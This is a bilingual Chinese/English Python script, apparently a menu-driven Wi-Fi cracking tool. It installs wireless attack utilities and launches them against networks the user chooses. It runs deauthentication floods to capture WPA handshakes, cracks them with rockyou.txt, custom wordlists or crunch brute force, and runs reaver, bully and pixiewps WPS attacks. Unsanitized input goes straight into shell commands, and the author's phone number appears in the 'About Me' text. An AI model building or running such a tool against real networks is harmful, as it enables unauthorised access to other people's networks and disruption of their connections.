# coding: utf-8
#!/usr/bin/env python
import os
import subprocess
from subprocess import check_call

# ============================================================
# 语言 / Language
# ============================================================
LANG = "zh"  # 默认中文 / default Chinese; 可在主菜单按 L 切换

STRINGS = {
    "installing_tools": {
        "zh": "\n正在安装所需工具\n",
        "en": "\nInstalling Needed Tools\n",
    },
    "menu_block": {
        "zh": """\033[1;32m
---------------------------------------------------------------------------------------
██╗    ██╗██╗███████╗██╗       ██████╗██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗
██║    ██║██║██╔════╝██║      ██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██║ █╗ ██║██║█████╗  ██║█████╗██║     ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔╝
██║███╗██║██║██╔══╝  ██║╚════╝██║     ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗
╚███╔███╔╝██║██║     ██║      ╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝       ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
                                                        Coded By BlackHatHacker-Ankit
---------------------------------------------------------------------------------------
(1)  开启监听模式
(2)  关闭监听模式
(3)  扫描网络
(4)  抓取握手包(需开启监听模式)
(5)  安装无线工具
(6)  使用 rockyou.txt 破解握手包(需先抓到握手包)
(7)  使用自定义字典破解握手包(需先抓到握手包)
(8)  无字典破解握手包(需 essid + 握手包)
(9)  生成字典
(10) WPS 攻击(需 BSSID + 监听模式)
(11) 扫描 WPS 网络

(L)  切换语言 / Switch Language    [当前: 中文]
(0)  关于作者
(00) 退出
-----------------------------------------------------------------------
""",
        "en": """\033[1;32m
---------------------------------------------------------------------------------------
██╗    ██╗██╗███████╗██╗       ██████╗██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗
██║    ██║██║██╔════╝██║      ██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗
██║ █╗ ██║██║█████╗  ██║█████╗██║     ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔╝
██║███╗██║██║██╔══╝  ██║╚════╝██║     ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗
╚███╔███╔╝██║██║     ██║      ╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║
 ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝       ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
                                                        Coded By BlackHatHacker-Ankit
---------------------------------------------------------------------------------------
(1)  Start monitor mode
(2)  Stop monitor mode
(3)  Scan Networks
(4)  Getting Handshake (monitor mode needed)
(5)  Install Wireless tools
(6)  Crack Handshake with rockyou.txt (Handshake needed)
(7)  Crack Handshake with wordlist    (Handshake needed)
(8)  Crack Handshake without wordlist (Handshake, essid needed)
(9)  Create wordlist
(10) WPS Networks attacks (Bssid, monitor mode needed)
(11) Scan for WPS Networks

(L)  切换语言 / Switch Language    [Current: English]
(0)  About Me
(00) Exit
-----------------------------------------------------------------------
""",
    },
    "prompt_choice": {
        "zh": "\n请输入你的选择: !# ",
        "en": "\nEnter your choise here : !# ",
    },
    "enter_interface_managed": {
        "zh": "\n请输入网卡接口:(默认 wlan0/wlan1)",
        "en": "\nEnter the interface:(Default(wlan0/wlan1))",
    },
    "enter_interface_monitor": {
        "zh": "\n请输入网卡接口:(默认 wlan0mon/wlan1mon)",
        "en": "\nEnter the interface:(Default(wlan0mon/wlan1mon))",
    },
    "press_ctrl_c_done": {
        "zh": "完成后按 CTRL+C",
        "en": "When Done Press CTRL+c",
    },
    "probe_hint": {
        "zh": "\n提示:Probe 列中可能含有密码,请把它们复制到字典文件",
        "en": "\nNote: Under Probe it might be Passwords So copy them to the worlist file",
    },
    "dont_attack_zero_data": {
        "zh": "\n如果目标网络 Data 为 0 不要攻击(浪费时间)",
        "en": "\nDon't Attack The Network if its Data is ZERO (you waste your time)",
    },
    "sort_hint": {
        "zh": "\n可以按 's' 键对网络列表排序",
        "en": "\nyou Can use 's' to arrange networks",
    },
    "enter_bssid": {
        "zh": "\n请输入目标网络的 BSSID:",
        "en": "\nEnter the bssid of the target?",
    },
    "enter_channel": {
        "zh": "\n请输入网络所在信道:",
        "en": "\nEnter the channel of the network?",
    },
    "enter_output_path": {
        "zh": "请输入输出文件路径:",
        "en": "Enter the path of the output file ?",
    },
    "enter_packet_count": {
        "zh": "\n请输入数据包数量 [1-10000] (0 = 不限制)",
        "en": "\nEnter the number of the packets [1-10000] ( 0 for unlimited number)",
    },
    "packet_count_hint": {
        "zh": "数据包数量与你和目标网络之间的距离有关",
        "en": "the number of the packets Depends on the Distance Between you and the network",
    },
    "wire_menu": {
        "zh": """
1) Aircrack-ng                          17) kalibrate-rtl
2) Asleap                               18) KillerBee
3) Bluelog                              19) Kismet
4) BlueMaho                             20) mdk3
5) Bluepot                              21) mfcuk
6) BlueRanger                           22) mfoc
7) Bluesnarfer                          23) mfterm
8) Bully                                24) Multimon-NG
9) coWPAtty                             25) PixieWPS
10) crackle                             26) Reaver
11) eapmd5pass                          27) redfang
12) Fern Wifi Cracker                   28) RTLSDR Scanner
13) Ghost Phisher                       29) Spooftooph
14) GISKismet                           30) Wifi Honey
15) Wifitap                             31) gr-scan
16) Wifite                              32) 返回主菜单
90) airgeddon
91) wifite v2

0) 安装全部无线工具
""",
        "en": """
1) Aircrack-ng                          17) kalibrate-rtl
2) Asleap                               18) KillerBee
3) Bluelog                              19) Kismet
4) BlueMaho                             20) mdk3
5) Bluepot                              21) mfcuk
6) BlueRanger                           22) mfoc
7) Bluesnarfer                          23) mfterm
8) Bully                                24) Multimon-NG
9) coWPAtty                             25) PixieWPS
10) crackle                             26) Reaver
11) eapmd5pass                          27) redfang
12) Fern Wifi Cracker                   28) RTLSDR Scanner
13) Ghost Phisher                       29) Spooftooph
14) GISKismet                           30) Wifi Honey
15) Wifitap                             31) gr-scan
16) Wifite                              32) Back to main menu
90) airgeddon
91) wifite v2

0) install all wireless tools
""",
    },
    "wire_prompt": {
        "zh": "请输入工具编号: >>> ",
        "en": "Enter The number of the tool : >>> ",
    },
    "about_me": {
        "zh": """
你好。
我叫 4nk17,一名道德黑客 / Bug Bounty 猎人,目前是网络安全研究员。
可在 Instagram 上找到我:

https://www.instagram.com/ankit_kanojiiya/

联系方式 +919768367597

欢迎随时联系,

""",
        "en": """
Hi.
My Name is 4nk17, A Ethical Hacker,Bug Bounty Hunter,Currently Working as Cyber Security Researcher.
you can find on Instagram

https://www.instagram.com/ankit_kanojiiya/

Contack me +919768367597

Feel Free to Contact,

""",
    },
    "enter_handshake_path": {
        "zh": "\n请输入握手包文件的路径:",
        "en": "\nEnter the path of the handshake file ?",
    },
    "press_ctrl_c_exit": {
        "zh": "\n按 CTRL+C 退出",
        "en": "\nTo exit Press CTRL +C",
    },
    "enter_wordlist_path": {
        "zh": "\n请输入字典文件的路径:",
        "en": "\nEnter the path of the wordlist ?",
    },
    "enter_essid": {
        "zh": "\n请输入网络的 ESSID:(请仔细输入,使用网络名称)",
        "en": "\nEnter the essid of the network ?(Be careful when you type it and use 'the name of the network') ",
    },
    "enter_min_length": {
        "zh": "\n请输入密码最小长度 (8/64):",
        "en": "\nEnter the minimum length of the password (8/64)?",
    },
    "enter_max_length": {
        "zh": "\n请输入密码最大长度 (8/64):",
        "en": "\nEnter the maximum length of the password (8/64)?",
    },
    "charset_menu": {
        "zh": """
---------------------------------------------------------------------------------------
(1)  小写字母                                          (abcdefghijklmnopqrstuvwxyz)
(2)  大写字母                                          (ABCDEFGHIJKLMNOPQRSTUVWXYZ)
(3)  数字                                              (0123456789)
(4)  符号                                              (!#$%/=?{}[]-*:;)
(5)  小写 + 大写                                       (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ)
(6)  小写 + 数字                                       (abcdefghijklmnopqrstuvwxyz0123456789)
(7)  大写 + 数字                                       (ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789)
(8)  符号 + 数字                                       (!#$%/=?{}[]-*:;0123456789)
(9)  小写 + 大写 + 数字                                (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789)
(10) 小写 + 大写 + 符号                                (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!#$%/=?{}[]-*:;)
(11) 小写 + 大写 + 数字 + 符号                         (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!#$%/=?{}[]-*:;)
(12) 你自己的字符 / 数字
-----------------------------------------------------------------------------------------
破解可能耗时数小时、数天、数周甚至数月
随着字典越来越大,速度会越来越慢
最终生成的密码列表可能高达几百 TB,请耐心等待
""",
        "en": """
---------------------------------------------------------------------------------------
(1)  Lowercase chars                                 (abcdefghijklmnopqrstuvwxyz)
(2)  Uppercase chars                                 (ABCDEFGHIJKLMNOPQRSTUVWXYZ)
(3)  Numeric chars                                   (0123456789)
(4)  Symbol chars                                    (!#$%/=?{}[]-*:;)
(5)  Lowercase + uppercase chars                     (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ)
(6)  Lowercase + numeric chars                       (abcdefghijklmnopqrstuvwxyz0123456789)
(7)  Uppercase + numeric chars                       (ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789)
(8)  Symbol + numeric chars                          (!#$%/=?{}[]-*:;0123456789)
(9)  Lowercase + uppercase + numeric chars           (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789)
(10) Lowercase + uppercase + symbol chars            (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!#$%/=?{}[]-*:;)
(11) Lowercase + uppercase + numeric + symbol chars  (abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!#$%/=?{}[]-*:;)
(12) Your Own Words and numbers
-----------------------------------------------------------------------------------------
Crack Password Could Take Hours,Days,Weeks,Months to complete
and the speed of cracking will reduce because you generate a Huge,Huge Passwordlist
may reach to Hundreds of TeRa Bits so Be patiant
""",
    },
    "enter_choice_simple": {
        "zh": "\n请输入你的选择:",
        "en": "\nEnter your choise here : ?",
    },
    "enter_own_chars": {
        "zh": "请输入你自己的字符 / 数字",
        "en": "Enter you Own Words and numbers",
    },
    "copy_password": {
        "zh": "复制密码后关闭工具",
        "en": "Copy the Password and Close the tool",
    },
    "enter_password_seed": {
        "zh": "\n请输入密码应包含的字符:",
        "en": "\nEnter what you want the password contain ?",
    },
    "wordlist_saved": {
        "zh": "字典已保存到 >>>>> {} ,文件名 SRART",
        "en": "The wordlist in >>>>> {} Named as SRART",
    },
    "wps_menu": {
        "zh": """
1) Reaver
2) Bully
3) Wifite (推荐)
4) PixieWps

0) 返回主菜单
""",
        "en": """
1)Reaver
2)Bully
3)wifite (Recommeneded)
4)PixieWps

0) Back to Main Menu
""",
    },
    "choose_wps_attack": {
        "zh": "请选择攻击类型(需要外置 WiFi 网卡):",
        "en": "Choose the kind of the attack(External WIFI Adapter Require) ?",
    },
    "not_found": {
        "zh": "未找到",
        "en": "Not Found",
    },
    "lang_switched_zh": {
        "zh": "已切换到中文",
        "en": "已切换到中文",
    },
    "lang_switched_en": {
        "zh": "Switched to English",
        "en": "Switched to English",
    },
}


def t(key, *args):
    """根据当前 LANG 取本地化文本;缺失时回退到英文,再回退到 key。"""
    s = STRINGS.get(key, {}).get(LANG)
    if s is None:
        s = STRINGS.get(key, {}).get("en", key)
    if args:
        try:
            return s.format(*args)
        except Exception:
            return s
    return s


print(t("installing_tools"))
cmd0 = os.system("apt-get install aircrack-ng crunch xterm wordlists reaver pixiewps bully xterm wifite")
cmd  = os.system("sleep 3 && clear")


def intro():
    global LANG
    cmd  = os.system("clear")
    print(t("menu_block"))
    print(t("prompt_choice"))
    raw = input("").strip()

    # 语言切换
    if raw.lower() == "l":
        LANG = "en" if LANG == "zh" else "zh"
        print(t("lang_switched_zh") if LANG == "zh" else t("lang_switched_en"))
        os.system("sleep 1")
        intro()
        return

    # 退出码 (00 和 0 都接受)
    if raw == "00":
        exit()
    if raw == "0":
        cmd = os.system("clear")
        print(t("about_me"))
        quit()

    # 其余统一按整数处理
    try:
        var = int(raw)
    except ValueError:
        print(t("not_found"))
        cmd = os.system("sleep 2")
        intro()
        return

    if var == 1 :
        print(t("enter_interface_managed"))
        interface = input("")
        order = "airmon-ng start {} && airmon-ng check kill".format(interface)
        geny  = os.system(order)
        intro()
    elif var == 2 :
        print(t("enter_interface_monitor"))
        interface = input("")
        order = "airmon-ng stop {} && service network-manager restart".format(interface)
        geny  = os.system(order)
        intro()
    elif var == 3 :
        print(t("enter_interface_monitor"))
        interface = input("")
        order = "airodump-ng {} -M".format(interface)
        print(t("press_ctrl_c_done"))
        cmd = os.system("sleep 3")
        geny  = os.system(order)
        cmd = os.system("sleep 10")
        intro()
    elif var == 4 :
        print(t("enter_interface_monitor"))
        interface = input("")
        order     = "airodump-ng {} -M".format(interface)
        print("\n" + t("press_ctrl_c_done"))
        print(t("probe_hint"))
        print(t("dont_attack_zero_data"))
        print(t("sort_hint"))
        cmd       = os.system("sleep 7")
        geny      = os.system(order)
        print(t("enter_bssid"))
        bssid     = str(input(""))
        print(t("enter_channel"))
        channel   = int(input())
        print(t("enter_output_path"))
        path = str(input(""))
        print(t("enter_packet_count"))
        print(t("packet_count_hint"))
        dist = int(input(""))
        order = "airodump-ng {} --bssid {} -c {} -w {} | xterm -e aireplay-ng -0 {} -a {} {}".format(interface,bssid,channel,path,dist,bssid,interface)
        geny = os.system(order)
        intro()
    elif var == 5 :
        def wire():
            cmd = os.system("clear")
            print(t("wire_menu"))
            w = int(input(t("wire_prompt")))
            if w == 1 :
                cmd = os.system("sudo apt-get update && apt-get install aircrack-ng")
            elif w == 90:
                print("sudo apt-get update && apt-get install git && git clone https://github.com/v1s1t0r1sh3r3/airgeddon.git")
            elif w == 91:
                print("sudo apt-get update && apt-get install git && git clone https://github.com/derv82/wifite2.git")
            elif w == 2 :
                cmd = os.system("sudo apt-get update && apt-get install asleep")
            elif w == 3 :
                cmd = os.system("sudo apt-get update && apt-get install bluelog")
            elif w == 4 :
                cmd = os.system("sudo apt-get update && apt-get install bluemaho")
            elif w == 5 :
                cmd = os.system("sudo apt-get update && apt-get install bluepot")
            elif w == 6 :
                cmd = os.system("sudo apt-get update && apt-get install blueranger")
            elif w == 7 :
                cmd = os.system("sudo apt-get update && apt-get install bluesnarfer")
            elif w == 8 :
                cmd = os.system("sudo apt-get update && apt-get install bully")
            elif w == 9 :
                cmd = os.system("sudo apt-get update && apt-get install cowpatty")
            elif w == 10 :
                cmd = os.system("sudo apt-get update && apt-get install crackle")
            elif w == 11 :
                cmd = os.system("sudo apt-get update && apt-get install eapmd5pass")
            elif w == 12 :
                cmd = os.system("sudo apt-get update && apt-get install fern-wifi-cracker")
            elif w == 13 :
                cmd = os.system("sudo apt-get update && apt-get install ghost-phisher")
            elif w == 14 :
                cmd = os.system("sudo apt-get update && apt-get install giskismet")
            elif w == 15 :
                cmd = os.system("apt-get install git && git clone git://git.kali.org/packages/gr-scan.git")
            elif w == 16 :
                cmd = os.system("sudo apt-get update && apt-get install kalibrate-rtl")
            elif w == 17 :
                cmd = os.system("sudo apt-get update && apt-get install killerbee-ng")
            elif w == 18 :
                cmd = os.system("sudo apt-get update && apt-get install kismet")
            elif w == 19 :
                cmd = os.system("sudo apt-get update && apt-get install mdk3")
            elif w == 20 :
                cmd = os.system("sudo apt-get update && apt-get install mfcuk")
            elif w == 21 :
                cmd = os.system("sudo apt-get update && apt-get install mfoc")
            elif w == 22 :
                cmd = os.system("sudo apt-get update && apt-get install mfterm")
            elif w == 23 :
                cmd = os.system("sudo apt-get update && apt-get install multimon-ng")
            elif w == 24 :
                cmd = os.system("sudo apt-get update && apt-get install pixiewps")
            elif w == 25 :
                cmd = os.system("sudo apt-get update && apt-get install reaver")
            elif w == 26 :
                cmd = os.system("sudo apt-get update && apt-get install redfang")
            elif w == 27 :
                cmd = os.system("sudo apt-get update && apt-get install rtlsdr-scanner")
            elif w == 28 :
                cmd = os.system("sudo apt-get update && apt-get install spooftooph")
            elif w == 29 :
                cmd = os.system("sudo apt-get update && apt-get install wifi-honey")
            elif w == 30 :
                cmd = os.system("sudo apt-get update && apt-get install wifitap")
            elif w == 31 :
                cmd = os.system("sudo apt-get update && apt-get install wifite")
            elif w == 32 :
                intro()
                return
            elif w == 0 :
                cmd = os.system("apt-get install -y aircrack-ng asleap bluelog blueranger bluesnarfer bully cowpatty crackle eapmd5pass fern-wifi-cracker ghost-phisher giskismet gqrx kalibrate-rtl killerbee kismet mdk3 mfcuk mfoc mfterm multimon-ng pixiewps reaver redfang spooftooph wifi-honey wifitap wifite")
            else:
                print(t("not_found"))
            wire()
        wire()
    elif var == 6:
        if  os.path.exists("/usr/share/wordlists/rockyou.txt")==True:
            print(t("enter_handshake_path"))
            path = str(input(""))
            order = "aircrack-ng {} -w /usr/share/wordlists/rockyou.txt".format(path)
            print(t("press_ctrl_c_exit"))
            geny  = os.system(order)
            sleep = os.system("sleep 5d")
            exit()
        elif os.path.exists("/usr/share/wordlists/rockyou.txt")==False:
            cmd = os.system("gzip -d /usr/share/wordlists/rockyou.txt.gz")
            print(t("enter_handshake_path"))
            path = str(input(""))
            order = "aircrack-ng {} -w /usr/share/wordlists/rockyou.txt".format(path)
            print(t("press_ctrl_c_exit"))
            geny  = os.system(order)
            sleep = os.system("sleep 5d")
            exit()
    elif var == 7 :
        print(t("enter_handshake_path"))
        path = str(input(""))
        print(t("enter_wordlist_path"))
        wordlist = str(input(""))
        order = ("aircrack-ng {} -w {}").format(path,wordlist)
        geny = os.system(order)
        exit()
    elif var == 8 :
        print(t("enter_essid"))
        essid = str(input(""))
        print(t("enter_handshake_path"))
        path = str(input(""))
        print(t("enter_min_length"))
        mini = int(input(""))
        print(t("enter_max_length"))
        max  = int(input(""))
        print(t("charset_menu"))
        print(t("enter_choice_simple"))
        set = str(input(""))
        if set == "1":
            test = str("abcdefghijklmnopqrstuvwxyz")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "2":
            test = str("ABCDEFGHIJKLMNOPQRSTUVWXYZ")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "3":
            test = str("0123456789")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "4":
            test = str("!#$%/=?{}[]-*:;")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "5":
            test = str("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "6":
            test = str("abcdefghijklmnopqrstuvwxyz0123456789")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "7":
            test = str("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "8":
            test = str("!#$%/=?{}[]-*:;0123456789")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "9":
            test = str("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "10":
            test = str("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!#$%/=?{}[]-*:;")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "11":
            test = str("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!#$%/=?{}[]-*:;")
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        elif set == "12":
            print(t("enter_own_chars"))
            test  = str(input(""))
            order = "crunch {} {} {} | aircrack-ng {} -e {} -w-".format(mini,max,test,path,essid)
            geny  = os.system(order)
        else:
            print("\n" + t("not_found"))
            intro()
        print(t("copy_password"))
        cmd5 = os.system("sleep 3d")
    elif var == 9 :
        print(t("enter_min_length"))
        mini = int(input(""))
        print(t("enter_max_length"))
        max  = int(input(""))
        print("\n" + t("enter_output_path"))
        path = str(input(""))
        print(t("enter_password_seed"))
        password = str(input(""))
        order = ("crunch {} {} {} -o {}").format(mini,max,password,path)
        geny = os.system(order)
        print(t("wordlist_saved", path))
    elif var == 10:
        cmd = os.system("clear")
        print(t("wps_menu"))
        print(t("choose_wps_attack"))
        attack = int(input(""))
        if attack == 1:
            print(t("enter_interface_monitor"))
            interface = str(input(""))
            print(t("enter_bssid"))
            bssid = str(input(""))
            order = ("reaver -i {} -b {} -vv").format(interface,bssid)
            geny = os.system(order)
            intro()
        elif attack == 2:
            print(t("enter_interface_monitor"))
            interface = str(input(""))
            print(t("enter_bssid"))
            bssid = str(input(""))
            print(t("enter_channel"))
            channel = int(input(""))
            order = ("bully -b {} -c {} --pixiewps {}").format(bssid,channel,interface)
            geny = os.system(order)
            intro()
        elif attack == 3:
            cmd = os.system("wifite")
            intro()
        elif attack == 4:
            print(t("enter_interface_monitor"))
            interface = str(input(""))
            print(t("enter_bssid"))
            bssid = str(input(""))
            order = ("reaver -i {} -b {} -K").format(interface,bssid)
            geny = os.system(order)
            intro()
        elif attack == 0 :
            intro()
    elif var == 11:
        print(t("enter_interface_monitor"))
        interface = str(input(""))
        order = "airodump-ng -M --wps {}".format(interface)
        geny = os.system(order)
        cmd = os.system("sleep 5 ")
        intro()
    else:
        print(t("not_found"))
        cmd = os.system("sleep 2")
        intro()


intro()
